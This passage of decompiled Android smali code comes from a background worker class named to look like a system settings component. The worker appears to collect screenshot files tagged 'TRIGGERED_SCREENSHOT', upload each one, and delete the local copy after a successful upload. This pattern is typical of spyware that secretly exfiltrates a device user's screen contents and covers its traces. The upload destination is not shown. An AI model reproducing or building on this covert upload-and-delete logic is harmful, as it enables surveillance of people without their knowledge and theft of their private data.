    invoke-virtual {v5, v6}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_8e

    .line 55
    const-string v5, "TRIGGERED_SCREENSHOT"

    .line 57
    :try_start_6a
    invoke-virtual {v3}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v6

    .line 58
    const-string v7, "sc_"

    invoke-virtual {v6, v7}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_85

    .line 59
    const-string v7, "_"

    invoke-virtual {v6, v7}, Ljava/lang/String;->lastIndexOf(Ljava/lang/String;)I

    move-result v7

    const/4 v8, 0x3

    if-le v7, v8, :cond_85

    .line 61
    invoke-virtual {v6, v8, v7}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v5
    :try_end_83
    .catch Ljava/lang/Exception; {:try_start_6a .. :try_end_83} :catch_84

    goto :goto_85

    :catch_84
    nop

    .line 66
    :cond_85
    :goto_85
    invoke-direct {p0, v3, v5, v0}, Lcom/android/system/settings/LogUploadWorker;->uploadFile(Ljava/io/File;Ljava/lang/String;Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_8e

    .line 67
    invoke-virtual {v3}, Ljava/io/File;->delete()Z

    :cond_8e
    add-int/lit8 v4, v4, 0x1

    goto :goto_52

    .line 74
    :cond_91
    invoke-static {}, Landroidx/work/ListenableWorker$Result;->success()Landroidx/work/ListenableWorker$Result;

    move-result-object v0

    return-object v0
.end method
